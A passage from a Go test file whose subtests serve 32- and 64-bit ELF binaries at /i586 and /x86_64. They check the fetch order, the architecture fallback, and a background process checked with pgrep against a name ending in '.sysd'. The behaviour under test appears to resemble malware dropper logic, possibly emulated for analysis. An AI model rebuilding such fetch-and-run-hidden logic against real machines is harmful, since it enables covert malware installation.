			t.Errorf("fetched = %v, want [/i586] (primary arch should succeed without fallback)", fetched)
		}
		if out != "RUPYOK\n" {
			t.Errorf("cmd output = %q, want %q", out, "RUPYOK\n")
		}
	})

	t.Run("wrong arch on primary triggers fallback to secondary", func(t *testing.T) {
		// Serve an incompatible 64-bit ELF at /i586 and a runnable 32-bit ELF at /x86_64
		// to confirm failed background exec does not satisfy `pgrep -f '.sysd$'`.
		fetched, out, _ := runCase(t, map[string][]byte{
			"/i586":   elfAMD64,
			"/x86_64": elf386,
		})
		if !slices.Equal(fetched, []string{"/i586", "/x86_64"}) {
			t.Errorf("fetched = %v, want [/i586 /x86_64]", fetched)
		}
		if out != "RUPYOK\n" {
			t.Errorf("cmd output = %q, want %q", out, "RUPYOK\n")
		}
	})
}
